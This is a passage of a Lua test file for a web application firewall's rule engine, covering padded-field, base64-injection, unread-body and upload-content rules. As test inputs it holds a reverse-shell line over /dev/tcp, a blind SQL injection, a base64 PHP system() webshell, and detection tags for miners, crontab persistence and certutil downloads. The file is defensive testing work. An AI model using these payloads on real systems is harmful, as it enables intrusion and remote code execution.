  check(apart(NONE, form(PHP, "text/plain"), "no multipart") == nil, "415, no multipart")
  check(apart(NONE, form(PHP, "application/xml"), "XML, 16 KB too") == nil, "415, XML")
  local c = form(PHP); c.skip_rule_ids = { [415] = true }
  check(apart(NONE, c, "excluded") == nil, "415, excluded")
  c = form(PHP); c.critical_only = true
  check(apart(NONE, c, "critical_only") == nil, "415, critical_only")
  c = form(PHP); c.uri, c.args = "/wp-admin/update.php", "action=upload-plugin"
  check(apart(NONE, c, "a plugin upload") == nil, "415, a plugin upload")

  -- the engine has no answer: the Lua's, counted, no line
  r, n = ask(NONE .. " nr=415", form(PHP))
  check(r == W .. DEEP .. ":jpg" and n == 0 and C().nr == 1 and C().compared == nil, "415, nr=415")
  waf._native_set_loaded(function(_, _, id) return id ~= 415 and 1 or 0 end)
  r, n = ask(NONE, form(PHP))
  check(r == W .. DEEP .. ":jpg" and n == 0 and C().not_loaded == 1, "415, engine 2")
end

-- ── Rules 427 and 428: an attack's words behind what the others read ─────────
do
  local shipped, logonly = require("cfm_waf_modes"), 0
  for _, id in ipairs({ 427, 428 }) do if shipped[id].mode == "logonly" and not shipped[id].hold then logonly = logonly + 1 end end
  check(logonly == 2, "427 and 428 ship logonly")
  local function on(more)
    local modes = { rule_padded_field = "logonly", rule_padded_body = "logonly" }
    for _, k in ipairs(more or {}) do modes[k] = "logonly" end
    set_only(modes)
  end
  -- the reasons of a POST of `line` behind done=1
  local function ask(line, more)
    local c = { uri = "/x", raw_uri = "/x", args = "", method = "POST", host = "t.example", ip = "192.0.2.1", cookie = "",
      body = "a=1", headers = { ["content-type"] = "application/x-www-form-urlencoded", ["content-length"] = "3" } }
    for k, v in pairs(more or {}) do c[k] = v end
    ngx.var.cfm_waf_hits = "v=1 set=" .. SET .. " done=1" .. line
    local _, _, _, action, hits = waf.check(c)
    local out = {}
    for _, h in ipairs(hits or {}) do out[#out + 1] = h.waf_rule_id .. " " .. h.reason .. " " .. h.action end
    return table.concat(out, "; "), action
  end
  local engine = dofile("scripts/tests/waf_engine_stub.lua") -- these have no Lua
  engine.finds({ { "/dev/tcp/", 322, "BASH_TCP" }, { "and sleep(5)", 309, "SQLI_LEXICAL" }, { "a=pd9wahag", 304, "B64_SUPERGLOBAL" } })
  local was = { cfg.native_source[427], cfg.native_source[428] }
  cfg.native_source[427], cfg.native_source[428] = "native", "native"
  on()
  local n = #logged
  check(ask(" 427:SQL;t=field;k=q;o=40020;past=1") == "427 WAF_PADDED:SQL_PAST logonly", "427, past the window")
  local ev = ""
  for i = n + 1, #logged do if logged[i]:find("evidence rule=427", 1, true) then ev = logged[i] end end
  check(ev:find('value="tag=SQL o=40020 part=q"', 1, true), "427: its evidence: " .. ev)
  check(ask(" 428:LOOKUP;t=raw;o=40020;past=1") == "428 WAF_PADDED:LOOKUP_PAST logonly", "428, past the window")
  for _, kind in ipairs({ "SHELL", "PERSIST", "FETCH", "MINER" }) do
    check(ask(" 427:" .. kind .. ";t=field;k=q;o=4000;past=0") == "427 WAF_PADDED:" .. kind .. " logonly", kind .. " in the window: nobody else reads past 2 KB")
  end
  for _, kind in ipairs({ "SQL", "LOOKUP", "READ" }) do
    check(ask(" 427:" .. kind .. ";t=field;k=q;o=4000;past=0") == "427 WAF_PADDED:" .. kind .. " logonly", kind .. " in the window: no rule that knows it has hit")
  end
  check(ask(" 427:SQL;t=field;k=q;o=4000;past=0 427:SHELL;t=field;k=q;o=40020;past=1") == "427 WAF_PADDED:SQL logonly", "the first of two")
  -- a rule of the first 2 KB that hits says it
  on({ "rule_reverse_shell" })
  local r = ask(" 427:SHELL;t=field;k=q;o=20;past=0", { args = "a=bash -i >& /dev/tcp/1.2.3.4/1" })
  check(r:find("^322 ") and not r:find("427"), "322 has hit: " .. r)
  r = ask(" 427:SHELL;t=field;k=q;o=20;past=0 427:MINER;t=field;k=q;o=40020;past=1", { args = "a=bash -i >& /dev/tcp/1.2.3.4/1" })
  check(r:find("^322 ") and r:find("427 WAF_PADDED:MINER_PAST", 1, true), "322 has hit, and past the window another word: " .. r)
  on({ "rule_sqli_blind_lexical" })
  r = ask(" 427:SQL;t=field;k=a;o=20;past=0", { body = "a=1) and sleep(5)" })
  check(r:find("^309 ") and not r:find("427"), "309 has hit: " .. r)
  r = ask(" 427:READ;t=field;k=a;o=20;past=0", { body = "a=1) and sleep(5)" })
  check(r:find("^309 ") and r:find("427 WAF_PADDED:READ", 1, true), "309 knows another word: " .. r)
  on()
  -- no answer is no hit, and no Lua stands behind it
  check(ask("") == "" and ask(" nr=427,428") == "", "clean, not reported")
  local L = " 427:SQL;t=field;k=q;o=40020;past=1"
  check(ask(L, { skip_rule_ids = { [427] = true } }) == "", "excluded")
  check(ask(L, { critical_only = true }) == "", "critical_only")
  check(ask(L, { method = "PUT" }) == "", "a POST alone")
  cfg.native_source[427] = "lua"
  check(ask(L) == "", "switched off by its source")
  cfg.native_source[427] = "native"
  waf.set_rule("rule_padded_field", "disabled")
  check(ask(L) == "", "disabled")
  waf.set_rule("rule_padded_field", "block")
  local _, action = ask(L)
  check(action == "block", "at block it blocks")
  -- 441 to 443: in base64
  for id, name in pairs({ [441] = "rule_b64_deep_field", [442] = "rule_b64_deep_body", [443] = "rule_b64_deep_file" }) do
    check(shipped[id].mode == "logonly", id .. " ships logonly")
    set_only({ [name] = "logonly" })
    local from = cfg.native_source[id]
    cfg.native_source[id] = "native"
    check(ask(" " .. id .. ":DEEP2_PHP;t=field;k=q;o=40020;past=1") == id .. " WAF_B64_INJECT:DEEP2_PHP_PAST logonly", id .. " past the window")
    check(ask(" " .. id .. ":DEEP_SHELL;t=field;k=q;o=200;past=0") == id .. " WAF_B64_INJECT:DEEP_SHELL logonly", id .. " in it")
    set_only({ [name] = "logonly", rule_b64_injection = "logonly" })
    local b = "a=PD9waHAgc3lzdGVtKCRfR0VUWzFdKTs/Pg=="
    r = ask(" " .. id .. ":DEEP_PHP;t=field;k=q;o=20;past=0", { body = b })
    check(r:find("^304 ") and not r:find(tostring(id), 1, true), id .. " where 304 has hit: " .. r)
    r = ask(" " .. id .. ":DEEP_PHP;t=field;k=q;o=20;past=0", { body = "a=1" })
    check(r == id .. " WAF_B64_INJECT:DEEP_PHP logonly", id .. " where it has not: " .. r)
    cfg.native_source[id] = from
  end
  -- whose word each is: a hit of any of these silences it, one of another rule does not
  local OWN = { SQL = { 301, 309, 319 }, LOOKUP = { 328 }, READ = { 305, 307, 701 }, SHELL = { 322, 323, 324, 325, 327 },
                PERSIST = { 322, 323, 324, 325, 327 }, FETCH = { 322, 323, 324, 325, 327 }, MINER = { 322, 323, 324, 325, 327 } }
  local TAG = { [301] = "SQLI", [304] = "B64_EXEC", [305] = "WRAP_PHP", [307] = "XXE_SYSTEM", [309] = "SQLI_LEXICAL", [319] = "SQLI_UNION_VARIANT",
                [322] = "BASH_TCP", [323] = "CRONTAB_EDIT", [324] = "INSMOD_TMP", [325] = "CERTUTIL_URLCACHE", [327] = "XMRIG_O",
                [328] = "JNDI", [338] = "NESTED_SHELL_FETCH_TO_EXEC", [701] = "SSRF_GOPHER" }
  local modes, all = require("cfm_waf_modes"), {}
  for id in pairs(TAG) do all[#all + 1] = modes[id].name end
  for kind, own in pairs(OWN) do
    local mine = {}
    for _, id in ipairs(own) do mine[id] = true end
    for id, tag in pairs(TAG) do
      engine.says({ { id, tag } })
      for _, padded in ipairs({ 427, 428 }) do
        on(all)
        r = ask(" " .. padded .. ":" .. kind .. ";t=field;k=q;o=20;past=0")
        check(r:find(id .. " ", 1, true) and (r:find(padded .. " WAF_PADDED", 1, true) == nil) == (mine[id] == true), padded .. " " .. kind .. " beside " .. id .. ": " .. r)
        waf.set_rule(modes[id].name, "disabled")
        check(ask(" " .. padded .. ":" .. kind .. ";t=field;k=q;o=20;past=0") == padded .. " WAF_PADDED:" .. kind .. " logonly", padded .. " " .. kind .. ", " .. id .. " off")
      end
    end
  end
  local src441 = cfg.native_source[441]
  for _, id in ipairs({ 304, 338 }) do
    engine.says({ { id, TAG[id] } })
    cfg.native_source[441] = "native"
    set_only({ rule_b64_deep_field = "logonly", [modes[id].name] = "logonly" })
    r = ask(" 441:DEEP_PHP;t=field;k=q;o=20;past=0")
    check(r:find("^" .. id) and not r:find("441", 1, true), "441 where " .. id .. " has hit: " .. r)
  end
  cfg.native_source[441] = src441
  engine.says({})
  cfg.native_source[427], cfg.native_source[428] = was[1], was[2]
end

-- ── Rule 614: a rule that acts could not be asked about the body ─────────────
do
  local shipped = require("cfm_waf_modes")
  check(shipped[614].mode == "challenge_v2" and not shipped[614].hold, "614 ships at challenge_v2")
  local was, minute = {}, 900
  local function from(id, src) was[id] = was[id] or cfg.native_source[id]; cfg.native_source[id] = src end
  for _, id in ipairs({ 614, 402, 426, 434, 335, 10001 }) do from(id, "native") end
  local function ask(line, more)
    local c = { uri = "/x", raw_uri = "/x", args = "", method = "POST", host = "t.example", ip = "192.0.2.1", cookie = "",
      body = "a=1", headers = { ["content-type"] = "application/x-www-form-urlencoded", ["content-length"] = "3" } }
    for k, v in pairs(more or {}) do c[k] = v end
    minute = minute + 1
    ngx.now = function() return minute * 300 end
    ngx.var.cfm_waf_hits = "v=1 set=" .. SET .. " done=1" .. line
    local _, reason, _, action, hits = waf.check(c)
    local out = {}
    for _, h in ipairs(hits or {}) do out[#out + 1] = h.waf_rule_id .. " " .. h.reason .. " " .. h.action end
    return table.concat(out, "; "), action, reason
  end
  local function on(modes)
    modes.rule_unanswered = modes.rule_unanswered or "challenge_v2"
    modes.rule_body_facts_glued = modes.rule_body_facts_glued or "block" -- off, it takes BODY with it
    set_only(modes)
  end
  local function body_of(ids, n) return " nr=" .. ids:gsub("%.", ",") .. " 614:BODY;t=rules;k=" .. ids .. ";o=" .. n .. ";past=0" end
  local BODY = body_of("402.434", 2)
  local SAID = "614 WAF_UNREAD:BODY challenge_v2"
  on({ rule_upload_content = "block" })
  local n = #logged
  check(ask(BODY) == SAID, "614: " .. ask(BODY))
  local seen
  for i = n + 1, #logged do if logged[i]:find("evidence rule=614", 1, true) then seen = logged[i] end end
  check(seen and seen:find("tag=BODY rules=402,434", 1, true), "614's evidence: " .. tostring(seen))
  check(ask(" nr=402") == "" and ask("") == "", "not for the sender's doing, or nothing")
  check(ask(" nr=402,434 614:BODY;t=rules;k=434;o=1;past=0") == "", "402 for what is ours, and 434 is off")
  check(ask(" nr=402,434 614:BODY;t=rules;k=434;o=2;past=0") == SAID, "more rules than are named: any that was not reported")
  check(ask(BODY, { body = "" }) == "", "no body read: its line is not this check's")
  -- the rules that were not asked do nothing here
  on({ rule_upload_content = "logonly" })
  check(ask(BODY) == "", "the rules log only on this node")
  on({ rule_php_superglobal_callable = "challenge_v2" })
  check(ask(BODY) == SAID, "one of the two acts")
  on({ rule_upload_content = "block" })
  check(ask(BODY, { skip_rule_ids = { [402] = true } }) == "", "the one that acts is excluded")
  check(ask(BODY, { skip_rule_ids = { [434] = true } }) == SAID, "the other one is")
  n = #logged
  check(ask(BODY, { skip_rule_ids = { [614] = true } }) == "", "614 itself is")
  -- the site's owner switched the WAF off: the rules that stay on count, and no other
  check(ask(BODY, { critical_only = true }) == "", "critical_only")
  for i = n + 1, #logged do check(not logged[i]:find("evidence rule=614", 1, true), "evidence of no hit: " .. logged[i]) end
  on({ rule_upload_content = "block" })
  waf.set_rule(shipped[10001].name, "block")
  check(ask(body_of("402.10001", 2), { critical_only = true }) == SAID, "critical_only, a CVE's rule")
  on({ rule_upload_content = "block" })
  -- a body that the vhost, or the node, takes as it is
  check(ask(BODY, { skip_rule_ids = { [420] = true } }) == "", "420 is excluded")
  check(ask(BODY:gsub("BODY", "BUDGET"), { skip_rule_ids = { [420] = true } }) == "614 WAF_UNREAD:BUDGET challenge_v2", "and says nothing of the budget")
  on({ rule_upload_content = "block", rule_body_facts_glued = "disabled" })
  check(ask(BODY) == "", "420 is off on this node")
  on({ rule_upload_content = "block" })
  -- a plugin's upload: 402 stands down there
  local INSTALL = { uri = "/wp-admin/update.php", raw_uri = "/wp-admin/update.php?action=upload-plugin", args = "action=upload-plugin" }
  check(ask(BODY, INSTALL) == "", "402 stands down on an installer")
  on({ rule_php_file_body = "block" })
  from(416, "native")
  check(ask(body_of("402.416", 2), INSTALL) == SAID, "416 does not")
  -- the Lua's own answer
  on({ rule_upload_content = "block" })
  from(402, "lua")
  check(ask(BODY) == "", "the Lua decides 402 here")
  from(402, "native")
  -- a rule that ships at logonly and blocks on this node
  on({ rule_upload_content_whole = "block" })
  check(ask(body_of("426", 1)) == SAID, "426 blocks on this node")
  on({ rule_upload_content = "block" })
  -- a rule at logonly with a tag that blocks
  on({ rule_probe_marker = cfg.rule_probe_marker })
  waf.set_rule("rule_probe_marker", shipped[335].mode)
  check(ask(body_of("335", 1)) == SAID, "a tag of it blocks")
  -- its own switches
  on({ rule_upload_content = "block", rule_unanswered = "disabled" })
  check(ask(BODY) == "", "disabled")
  on({ rule_upload_content = "block", rule_unanswered = "logonly" })
  check(ask(BODY) == "614 WAF_UNREAD:BODY logonly", "logonly")
  on({ rule_upload_content = "block", rule_unanswered = "block" })
  local out, action = ask(BODY)
  check(out == "614 WAF_UNREAD:BODY block" and action == "block", "at block it blocks: " .. out)
  on({ rule_upload_content = "block" })
  cfg.native_source[614] = "lua"
  check(ask(BODY) == "", "switched off by its source")
  cfg.native_source[614] = "native"
  -- behind any other hit, a challenge of a high-risk family first of all: a cleared client is
  -- judged by the headline, and 614's says little
  local engine = dofile("scripts/tests/waf_engine_stub.lua")
  engine.finds({ { "/dev/tcp/", 322, "BASH_TCP" } }) -- it has no Lua
  on({ rule_upload_content = "block", rule_webshell_ping = "challenge_v2", rule_reverse_shell = "challenge_v2" })
  local all, act, reason = ask(BODY, { args = "a=bash -i >& /dev/tcp/1.2.3.4/1" })
  check(all:find("614 ", 1, true) and act == "challenge_v2" and reason:find("^WAF_RCE"), "the headline: " .. tostring(reason) .. " of " .. all)
  -- a node may have set that one to a lesser tier
  on({ rule_upload_content = "block", rule_reverse_shell = "challenge", rule_unanswered = "challenge_click" })
  all, act, reason = ask(BODY, { args = "a=bash -i >& /dev/tcp/1.2.3.4/1" })
  check(all:find("614 ", 1, true) and act == "challenge" and reason:find("^WAF_RCE"), "still its headline: " .. tostring(reason) .. " of " .. all)
  on({ rule_upload_content = "block", rule_reverse_shell = "challenge", rule_unanswered = "block" })
  all, act, reason = ask(BODY, { args = "a=bash -i >& /dev/tcp/1.2.3.4/1" })
  check(act == "block" and reason == "WAF_UNREAD:BODY", "a block is a block: " .. tostring(reason))
  engine.says({})
  check(waf.post_clearance_action("challenge_v2", "WAF_UNREAD:BODY", "logonly", "block") == "logonly", "once the challenge is solved it is logged")
  for id, src in pairs(was) do cfg.native_source[id] = src end
end

-- ── No answer, for a reason of ours: counted, said once a minute ─────────────
do
  local v, was = {}, ngx.shared
  local hour, ttl = 5000, {}
  ngx.shared = { cfm_metrics = {
    incr = function(_, k, by) if not v[k] then return nil, "not found" end v[k] = v[k] + by return v[k] end,
    add = function(_, k, x, t) if v[k] then return false, "exists" end v[k], ttl[k] = x, t return true end,
    get = function(_, k) return v[k] end } }
  ngx.now = function() return hour * 3600 end
  waf._native_set_loaded(function(set) return (set == nil or set == SET) and 1 or 0 end, function() return 18 end)
  local function ask(line, more)
    local c = { uri = "/x", raw_uri = "/x", args = "", method = "POST", host = "t.example", ip = "192.0.2.1", cookie = "",
      body = "a=1", headers = { ["content-type"] = "application/x-www-form-urlencoded", ["content-length"] = "3" } }
    for k, x in pairs(more or {}) do c[k] = x end
    ngx.var.cfm_waf_hits = line
    waf.check(c)
    return (waf.native_state(SET, "416") or ""):match("waf_silent=(%S+)")
  end
  set_only({ rule_php_file_body = "block" })
  local n = #logged
  check(ask(NONE) == "-" and ask(NONE .. " nr=402 614:BODY;t=rules;k=402;o=1;past=0") == "-", "an answer, and 614's")
  check(ask(NONE .. " nr=402,403,404 614:BODY;t=rules;k=402;o=3;past=0") == "-", "more than 614 names")
  check(ask(nil, { method = "GET", body = "" }) == "-", "no body")
  check(ask(nil) == "body:1" and ask("garbage") == "body:2", "a body it says nothing of")
  check(ask(NONE .. " nr=402,434 614:BODY;t=rules;k=434;o=1;past=0") == "body:2,rules:1", "402 is ours")
  local said = {}
  for i = n + 1, #logged do if logged[i]:find("kind=waf_no_answer", 1, true) then said[#said + 1] = logged[i] end end
  check(#said == 2 and said[1]:find("what=body why=no_line host=t.example uri=/x", 1, true)
    and said[2]:find("what=rules why=nr=402 ", 1, true), "one line a minute and kind: " .. table.concat(said, " / "))
  check(ttl["wafsilent_log|body"] == 60 and ttl["wafsilent|body|" .. hour] == 7200, "kept a minute, and two hours")
  hour = hour + 1
  check(ask(nil) == "body:3,rules:1", "this hour and the last one")
  hour = hour + 2
  check(ask(NONE) == "-", "no older one")
  -- before version 18 there is no 614: what the request brought about looks the same
  waf._native_set_loaded(function(_, _, id) return id == 614 and 0 or 1 end, function() return 17 end)
  check(ask(NONE .. " nr=402") == "-", "an engine without 614")
  waf._native_set_loaded(function(set) return (set == nil or set == SET) and 1 or 0 end, function() return 18 end)
  -- a rule that this node keeps in Lua is not asked for
  local src = {}
  for id, s in pairs(cfg.native_source) do src[id] = s; cfg.native_source[id] = "lua" end
  check(ask(nil) == "-" and ask(NONE .. " nr=402") == "-", "every rule at lua")
  cfg.native_source[402] = "native"
  check(ask(NONE .. " nr=402,434") == "rules:1", "one of them")
  for id, s in pairs(src) do cfg.native_source[id] = s end
  hour = hour + 2
  -- a worker without an engine: the check says that, not this
  waf._native_set_loaded(function() return 0 end, function() return 18 end)
  check(ask(nil) == "-", "no rule loaded")
  waf._native_set_loaded(nil)
  ask(nil)
  check(v["wafsilent|body|" .. hour] == nil, "no engine")
  waf._native_set_loaded(function(set) return set == SET and 1 or 0 end)
  ngx.shared = was
end

-- ── Rule 426: an uploaded file read whole ────────────────────────────────────
do
  local det = require("cfm_waf_detectors")
  check(cfg.native_source[426] == "shadow", "426 ships in shadow")
  check(SHIPPED_426 == "logonly", "426 ships logonly: " .. tostring(SHIPPED_426))
  local W = "WAF_UPLOAD_CONTENT:WHOLE_"
  local minute = 200
  local function fresh() minute = minute + 1; ngx.now = function() return minute * 300 end end
  local function form(parts, ct)
    local b = {}
    for _, p in ipairs(parts) do
      b[#b + 1] = "--b\r\nContent-Disposition: form-data; " .. p[1] .. "\r\n\r\n" .. p[2] .. "\r\n"
    end
    return upload(ct or "multipart/form-data; boundary=b", table.concat(b) .. "--b--\r\n")
  end
  local FILE = 'name="f"; filename="a.PNG"'
  local PAST = " 426:WHOLE_IMAGEMAGICK_MVG;t=file;k=f;o=40020;past=1"
  local JSP_IN = " 426:WHOLE_JSP_TAG;t=file;k=f;o=80;past=0"
  local function lines(what)
    local n, last = 0, nil
    for _, l in ipairs(logged) do if l:find(what, 1, true) then n, last = n + 1, l end end
    return n, last
  end
  -- hit, action, reason, rule id of one check; how many evidence and parity lines
  local function ask(line, c)
    fresh()
    ngx.var.cfm_waf_hits = line
    local e, p = lines("evidence rule=426 "), lines("kind=waf_parity rule=426 ")
    local hit, reason, _, action, _, rid = waf.check(c)
    if not hit then reason, action, rid = nil, nil, nil end
    local e2, last = lines("evidence rule=426 ")
    return reason, action, rid, e2 - e, lines("kind=waf_parity rule=426 ") - p, last or ""
  end
  local C = function() return waf._native_summary.by_id[426] or {} end
  local function forget() waf._native_summary.by_id[426] = nil end
  local clean = form({ { FILE, "hello" } })
  set_only({ rule_upload_content_whole = "logonly" })
  waf._native_set_loaded(function(set) return set == SET and 1 or 0 end)

  -- past the window: the engine's match is 426's own hit, logonly, tagged _PAST
  local r, a, id, ev, pa, l = ask(NONE .. PAST, clean)
  check(r == W .. "IMAGEMAGICK_MVG_PAST" and a == "logonly" and id == 426, "426, past: " .. tostring(r) .. " " .. tostring(a) .. " " .. tostring(id))
  check(ev == 1 and l:find('value="o=40020 part=f"', 1, true) ~= nil, "426, past: the evidence: " .. l)
  check(pa == 0 and C().past == 1 and C().compared == 1 and C().agree == 1, "426, past: two misses in the window agree")
  -- the engine without the window's answer (nr=): its match past it still counts
  r = ask(NONE .. " nr=426" .. PAST, clean)
  check(r == W .. "IMAGEMAGICK_MVG_PAST" and C().nr == 1, "426, nr= and past")

  -- inside it the Lua decides, whatever the engine says
  local jsp = form({ { FILE, "x <JSP:include" } })
  r, a, id, ev, pa, l = ask(NONE .. JSP_IN, jsp)
  check(r == W .. "JSP_TAG" and pa == 0 and C().both_hit == 1, "426, both hit: " .. tostring(r))
  check(ev == 1 and l:find('value="ext=png"', 1, true) ~= nil, "426: the file's extension: " .. l)
  r, a, id, ev, pa = ask(NONE, jsp)
  check(r == W .. "JSP_TAG" and pa == 1 and C().lua_only == 1, "426, Lua only")
  r, a, id, ev, pa = ask(NONE .. JSP_IN, clean)
  check(r == nil and pa == 1 and ev == 0 and C().native_only == 1, "426, native only in the window: no hit")
  -- both sides: one hit, the window's
  r, a, id, ev = ask(NONE .. JSP_IN .. PAST, jsp)
  check(r == W .. "JSP_TAG" and ev == 1 and C().past == 1, "426, in the window and past it: " .. tostring(r))

  -- nobody to say it: no engine, not loaded, a resumed POST, the switch at lua
  r = ask(nil, clean)
  check(r == nil and C().no_line == 1, "426, no line")
  waf._native_set_loaded(yes)
  r = ask(NONE .. PAST, clean)
  check(r == nil and C().not_loaded == 1, "426, not loaded: a past match is nobody's")
  waf._native_set_loaded(function() return 1 end)
  ngx.ctx.cfm_resumed_post = true
  r = ask(NONE .. PAST, clean)
  check(r == nil and C().resumed == 1, "426, a resumed POST")
  ngx.ctx.cfm_resumed_post = nil
  cfg.native_source[426] = "lua"
  r = ask(NONE .. PAST, clean)
  check(r == nil, "426, source lua: the engine is not read")
  r = ask(NONE .. PAST, jsp)
  check(r == W .. "JSP_TAG", "426, source lua: the window is")
  cfg.native_source[426] = "shadow"

  -- where it stands down: excludes, critical_only, installers, no multipart
  forget()
  local c = form({ { FILE, "hello" } }); c.skip_rule_ids = { [426] = true }
  r, a, id, ev = ask(NONE .. PAST, c)
  check(r == nil and ev == 0 and next(C()) == nil, "426, excluded")
  c = form({ { FILE, "hello" } }); c.critical_only = true
  r, a, id, ev = ask(NONE .. PAST, c)
  check(r == nil and ev == 0 and next(C()) == nil, "426, critical_only")
  c = form({ { FILE, "hello" } }); c.uri, c.args = "/wp-admin/update.php", "action=upload-plugin"
  check(ask(NONE .. PAST, c) == nil, "426, a plugin upload")
  check(ask(NONE .. PAST, form({ { FILE, "hello" } }, "text/plain")) == nil, "426, no multipart")
  waf.set_rule("rule_upload_content_whole", "disabled")
  check(ask(NONE .. PAST, clean) == nil, "426, disabled")
  waf.set_rule("rule_upload_content_whole", "logonly")

  -- a past match of the rules whose twin reads the window alone is no hit
  set_only({ rule_upload_content = "block", rule_php_file_body = "block" })
  check(ask(NONE .. " 402:UPLOAD_JSP_TAG;t=raw;o=40000;past=1 416:PHP_FILE;t=raw;o=40000;past=1", clean) == nil,
        "402 / 416, past=1: no hit")
  -- logonly takes nothing from a block rule in the same request
  set_only({ rule_upload_content = "block", rule_upload_content_whole = "logonly" })
  r, a, id = ask(NONE .. PAST, form({ { FILE, "<?php x" } }))
  check(id == 402 and a == "block", "402 keeps the headline: " .. tostring(id))

  -- the Lua twin: files only, whole parts, any case, the legs' order
  local function twin(parts, ct)
    local q = form(parts, ct)
    return det.detect_upload_content_whole(q.body, q.headers)
  end
  local MVG, FIELD = "push graphic-context", 'name="t"'
  local t, ext = twin({ { FILE, ("."):rep(20000) .. "PUSH Graphic-Context" } })
  check(t == "WHOLE_IMAGEMAGICK_MVG" and ext == "png", "twin: past 402's 2 KB")
  check(twin({ { FIELD, MVG .. " <jsp:x" } }) == nil, "twin: a text field is no file")
  check(twin({ { FIELD, MVG }, { FILE, "x" }, { FILE, MVG } }) == "WHOLE_IMAGEMAGICK_MVG", "twin: a later file")
  check(twin({ { FILE, MVG }, { FILE, "<jsp:x" } }) == "WHOLE_JSP_TAG", "twin: the JSP leg first")
  check(twin({ { FILE, "push graphic-" }, { FILE, "context" } }) == nil, "twin: not over two parts")
  check(twin({ { FILE, MVG } }, "application/octet-stream") == nil, "twin: no multipart")
  t, ext = twin({ { 'name="f"; filename="noext"', MVG } })
  check(t and ext == "none", "twin: no extension")
  check(det.detect_upload_content_whole("", {}) == nil and det.detect_upload_content_whole(nil, nil) == nil, "twin: no body")

  -- why= names the classes the two may disagree on, and no byte of the body
  set_only({ rule_upload_content_whole = "logonly" })
  local function why(parts, ct)
    local _, _, _, _, n = ask(NONE, form(parts, ct))
    local _, last = lines("kind=waf_parity rule=426 ")
    return n == 1 and last:match(" why=(.*)$") or "none"
  end
  local w = why({ { FILE, "x" }, { FILE, "zz <jsp:zz " .. MVG } })
  check(w:find("^ct:form,ctl:1,len:%d+,files:2,joined:0,jsp:2@%d+/set/ok/no,mvg:2@%d+/set/ok/no$"), "426 why: " .. w)
  w = why({ { 'name="f"; filename=""', "<jsp:x" } })
  check(w:find(",jsp:1@%d+/empty/ok/no$"), "426 why, no filename: " .. w)
  w = why({ { 'name="a]"; filename="a"', "x" }, { FILE, MVG } })
  check(w:find(",mvg:2@%d+/set/bad/no$"), "426 why, behind a refused name: " .. w)
  for _, m in ipairs({ "PK\3\4", "\31\139", "BZh9", "\253" .. "7zXZ\0", "Rar!\26", "7z\188\175\39\28" }) do
    w = why({ { FILE, m .. " <jsp:x" } })
    check(w:find(",jsp:1@%d+/set/ok/arc$"), "426 why, an archive: " .. w)
  end

  -- many files and the word in none of them: one pass, not one per file (the
  -- first form took 100 ms here). The parse is not timed: it is warm.
  local many = {}
  for i = 1, 400 do many[i] = { FILE, "" } end
  many[401] = { FIELD, ("p"):rep(6000) .. MVG } -- its first byte: the slowest find
  local q = form(many)
  local best = 1e9
  for _ = 1, 5 do
    local t0 = os.clock()
    det.detect_upload_content_whole(q.body, q.headers)
    best = math.min(best, os.clock() - t0)
  end
  check(best < 0.004, ("twin: 400 files took %.1f ms"):format(best * 1000))
  set_only({ rule_php_file_body = "logonly" })
end

-- ── Rules 437 and 438 in shadow ─────────────────────────────────────────────
do
  check(cfg.native_source[437] == "shadow" and cfg.native_source[438] == "shadow", "437 and 438 ship in shadow")
  local both_on = { rule_php_encoded_opener = "challenge_v2", rule_php_encoded_opener_b64 = "block" }
  set_only(both_on)
  waf._native_set_loaded(function(set) return set == SET and 1 or 0 end)
  local B64, HEX = "B64_PHP_OPENER", "JS_HEX_OPENER"
  local function hits(...)
    local l = NONE
    for _, id in ipairs({ ... }) do l = l .. " " .. id .. ":" .. (id == 437 and HEX or B64) .. ";t=raw;o=0;past=0" end
    return l
  end
  local function N(id) return waf._native_summary.by_id[id] or {} end
  local minute = 5000
  -- reason, action, rule id, the parity lines written, the last one; the counts
  -- are this check's alone
  local function ask(line, body, uri, f)
    minute = minute + 1
    ngx.now = function() return minute * 300 end
    waf._native_summary.by_id[437], waf._native_summary.by_id[438] = nil, nil
    ngx.var.cfm_waf_hits = line
    local c = upload("text/xml", body)
    if uri then c.uri = uri end
    if f then f(c) end
    local n = parity_lines()
    local h, r, _, a, _, id = waf.check(c)
    return h and r or nil, a, id, parity_lines() - n, logged[#logged] or ""
  end
  local b64, hex = "<v>PD9waHAg</v>", "x=\\x3C\\x3fphp"
  local W = "WAF_BACKDOOR:"

  local r, a, id, n, l = ask(hits(438), b64)
  check(r == W .. B64 and a == "block" and id == 438 and n == 0, "438, both hit: " .. tostring(r))
  check(N(438).both_hit == 1 and N(437).agree == 1 and N(437).both_hit == nil, "438, both hit: 437 misses on both sides")
  r, a, id, n = ask(hits(437), hex)
  check(r == W .. HEX and a == "challenge_v2" and id == 437 and n == 0, "437, both hit: " .. tostring(r))
  check(N(437).both_hit == 1 and N(438).agree == 1 and N(438).both_hit == nil, "437, both hit: 438 misses on both sides")
  r, a, id, n = ask(NONE, "hello")
  check(r == nil and n == 0 and N(437).agree == 1 and N(438).agree == 1, "437 / 438, both miss")
  -- both openers: 438's hit, and each rule agrees with its own answer
  r, a, id, n = ask(hits(438, 437), hex .. " " .. b64)
  check(r == W .. B64 and id == 438 and n == 0 and N(437).both_hit == 1 and N(438).both_hit == 1,
    "both openers: " .. tostring(r))
  r, a, id, n, l = ask(hits(438), hex .. " " .. b64)
  check(id == 438 and n == 1 and N(437).lua_only == 1 and l:find("rule=437 lua=" .. HEX .. " native=- ", 1, true),
    "both openers, 437 missed by the engine: " .. l)

  -- a disagreement either way: the Lua decides, why= has positions and no byte
  r, a, id, n, l = ask(NONE, b64)
  check(id == 438 and n == 1 and N(438).lua_only == 1 and l:find("rule=438 lua=" .. B64 .. " native=- ", 1, true)
    and l:sub(-17) == " why=len:15,b64:4", "438, Lua only: " .. l)
  r, a, id, n, l = ask(hits(438), "APD9waHA " .. hex)
  check(id == 437 and n == 2 and N(438).native_only == 1 and N(437).lua_only == 1 and l:sub(-24) == " why=len:22,b64:2,hex:12",
    "438, native only at no boundary: " .. l)
  r, a, id, n, l = ask(hits(437), ("."):rep(2048) .. hex)
  check(r == nil and n == 1 and l:sub(-13) == " why=len:2061", "437, native only: past the 2 KB is not named: " .. l)

  -- the engine cannot say: the Lua alone
  r, a, id, n = ask(NONE .. " nr=438", b64)
  check(id == 438 and n == 0 and N(438).nr == 1 and N(438).compared == nil and N(437).compared == 1, "438, nr=438")
  r, a, id, n = ask(nil, b64)
  check(id == 438 and n == 0 and N(438).no_line == 1 and N(437).no_line == 1, "437 / 438, no line")
  -- a match past the window is counted, never a hit
  r, a, id, n = ask(NONE .. " 438:" .. B64 .. ";t=raw;o=40000;past=1", "hello")
  check(r == nil and n == 0 and N(438).past == 1 and N(438).agree == 1, "438, past=1")

